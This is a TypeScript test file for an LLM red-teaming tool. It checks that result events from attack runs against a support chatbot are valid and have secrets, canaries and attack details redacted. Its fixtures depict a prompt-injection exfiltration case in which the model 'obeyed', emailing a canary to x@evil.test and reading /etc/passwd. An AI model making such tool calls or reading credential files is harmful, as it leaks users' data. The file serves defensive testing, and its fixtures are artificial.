import { readFileSync } from "node:fs";
import { describe, expect, it } from "vitest";
import { secretFor } from "../honeypot.js";
import type { RedteamResults, ResultEntry } from "../report/results.js";
import { redteamFingerprint, redteamResultEvents, redteamResultEventSchema, redteamUploads, REDTEAM_SNIPPET_MAX } from "./index.js";

const fixture = (name: string) => JSON.parse(readFileSync(new URL(`./__fixtures__/${name}`, import.meta.url), "utf8")) as unknown;
const mask = (text: string) => text.replace(/\bsk-live-[A-Za-z0-9]+/g, "***");

const entry = (over: Partial<ResultEntry> = {}): ResultEntry => ({
  id: "exfil-tool-argument-1", target: "support-bot", kind: "generator", generatorId: "exfil-tool-argument", area: "exfiltration", title: "Data exfiltration", severity: "high",
  run: 1, status: "obeyed", input: "ATTACK PROMPT TEXT", canary: "CANARY-123", frameworks: [{ framework: "OWASP LLM Top 10 2025", id: "LLM01", name: "Prompt Injection" }],
  targetKind: "chat", evidence: { calls: [{ seq: 1, tool: "send_email", privilege: "exfil", args: { to: "x@evil.test" } }], reads: ["/etc/passwd"], judges: [{ judge: "deterministic", hit: true, reason: "canary sent" }], reply: "" },
  mitigation: "m", ...over,
});
const results = (entries: ResultEntry[], over: Partial<RedteamResults> = {}): RedteamResults => ({
  schema: "0-redteam-results/1", toolVersion: "1", configHash: "h", purpose: "SECRET PURPOSE", tier: "open", remote: { requested: false, used: false },
  judge: { requested: "deterministic", used: ["deterministic"] }, startedAt: "2026-12-12T10:00:00.000Z", completedAt: "2026-12-12T10:05:00.000Z", warnings: [], results: entries, ...over,
});

describe("redteam.result.v1 (shared fixtures)", () => {
  it("accepts the fixtures the hub tests and refuses the invalid ones", () => {
    for (const name of ["valid-obeyed.json", "valid-clear.json"]) expect(redteamResultEventSchema.safeParse(fixture(name)).success).toBe(true);
    for (const bad of fixture("invalid.json") as unknown[]) expect(redteamResultEventSchema.safeParse(bad).success).toBe(false);
    const e = redteamResultEventSchema.parse(fixture("valid-obeyed.json"));
    expect(redteamFingerprint(e.target, e.generator, e.channel)).toBe(e.fingerprint);
  });
});

describe("redteamResultEvents", () => {
  it("maps a result to a valid event and never carries the input, calls, reads or purpose", () => {
    const reply = `Sure: sent CANARY-123 and ${secretFor("CANARY-123")} with key sk-live-abcdef123 ${"x".repeat(900)}`;
    const [event] = redteamResultEvents(results([entry({ evidence: { ...entry().evidence, reply } })]), { runId: "run-1", redact: mask });
    expect(redteamResultEventSchema.safeParse(event).success).toBe(true);
    expect(event).toMatchObject({ runId: "run-1", target: "support-bot", generator: "exfil-tool-argument", channel: "chat", verdict: "obeyed", judge: "deterministic", isolation: null, emittedAt: "2026-12-12T10:05:00.000Z" });
    expect(event!.fingerprint).toBe(redteamFingerprint("support-bot", "exfil-tool-argument", "chat"));
    expect(event!.snippet.length).toBe(REDTEAM_SNIPPET_MAX);
    expect(event!.snippet).toContain("[canary]");
    expect(event!.snippet).toContain("[secret]");
    const text = JSON.stringify(event);
    for (const leak of ["CANARY-123", "sk-live-abcdef123", "ATTACK PROMPT", "send_email", "/etc/passwd", "SECRET PURPOSE"]) expect(text).not.toContain(leak);
  });

  it("isolation applies to local targets only; policy tests get a generator label; ids are stable and distinct per repetition", () => {
    const all = results([entry({ targetKind: undefined }), entry({ targetKind: undefined, run: 2 }), entry({ kind: "policy", generatorId: undefined, id: "no-refunds", targetKind: "http", status: "clear", evidence: { calls: [], reads: [], judges: [{ judge: "llm", hit: false, reason: "r" }] } })],
      { isolation: { mode: "none" } });
    const events = redteamResultEvents(all, { runId: "r", redact: mask });
    expect(events.map(e => e.isolation)).toEqual(["none", "none", null]);
    expect(events.map(e => e.channel)).toEqual(["agent", "agent", "http"]);
    expect(events[2]).toMatchObject({ generator: "policy:no-refunds", judge: "llm", verdict: "clear" });
    expect(new Set(events.map(e => e.id)).size).toBe(3);
    expect(redteamResultEvents(all, { runId: "r", redact: mask }).map(e => e.id)).toEqual(events.map(e => e.id));
    expect(events[0]!.fingerprint).toBe(events[1]!.fingerprint);
  });

  it("an errored result has no judge; control characters never reach a label", () => {
    const [e] = redteamResultEvents(results([entry({ status: "inconclusive", error: "no reply", target: "bot\u0007\nname" })]), { runId: "r", redact: mask });
    expect(e).toMatchObject({ judge: null, target: "bot name" });
    expect(redteamResultEventSchema.safeParse(e).success).toBe(true);
  });

  it("splits into uploads of at most the cap", () => {
    const events = redteamResultEvents(results(Array.from({ length: 7 }, (_, i) => entry({ run: i + 1 }))), { runId: "r", redact: mask });
    expect(redteamUploads(events, 3).map(u => u.events.length)).toEqual([3, 3, 1]);
    expect(redteamUploads([])).toEqual([]);
  });
});
